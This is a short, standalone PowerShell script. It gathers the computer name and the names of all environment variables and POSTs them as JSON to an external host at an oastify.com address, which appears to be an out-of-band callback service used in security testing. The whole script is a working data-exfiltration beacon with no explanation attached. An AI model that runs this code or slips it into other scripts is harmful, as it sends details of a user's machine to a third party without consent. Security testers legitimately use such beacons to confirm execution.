$endpoint = "http://myoxus0afkybsg4r57be3ctcf3lu9mxb.oastify.com"

$payload = @{
    host = $env:COMPUTERNAME
    vars = (Get-ChildItem Env: | Select-Object -ExpandProperty Name)
}

Invoke-RestMethod `
    -Uri $endpoint `
    -Method POST `
    -ContentType "application/json" `
    -Body ($payload | ConvertTo-Json)